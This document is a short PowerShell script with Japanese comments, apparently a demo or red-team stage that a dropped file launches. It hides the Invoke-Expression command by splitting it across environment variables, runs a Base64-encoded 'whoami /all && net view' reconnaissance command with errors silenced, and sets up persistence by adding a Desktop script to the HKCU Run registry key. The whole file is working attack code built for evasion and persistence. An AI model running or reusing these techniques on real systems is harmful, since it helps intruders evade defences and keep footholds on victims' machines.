# 着地したファイルが起動する本命の処理（難読化偵察＋永続化）

# IEXを環境変数で分割
[Environment]::SetEnvironmentVariable("PT_I", "I", "User")
[Environment]::SetEnvironmentVariable("PT_E", "e", "User")
[Environment]::SetEnvironmentVariable("PT_X", "x", "User")

# whoami /all && net view のBase64
$secretPayload = "d2hvYW1pIC9hbGwgJiYgbmV0IHZpZXc="

$i = [Environment]::GetEnvironmentVariable("PT_I", "User")
$e = [Environment]::GetEnvironmentVariable("PT_E", "User")
$x = [Environment]::GetEnvironmentVariable("PT_X", "User")

# IEXを動的に組み立てて実行（難読化偵察）
powershell.exe -NoProfile -Command "$i$e$x ([System.Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('$secretPayload')))" 2>$null

# 永続化（スタートアップ登録）
$dlPath = "$([Environment]::GetFolderPath('Desktop'))\demo_payload.ps1"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "DemoSecurityTest" -Value $dlPath
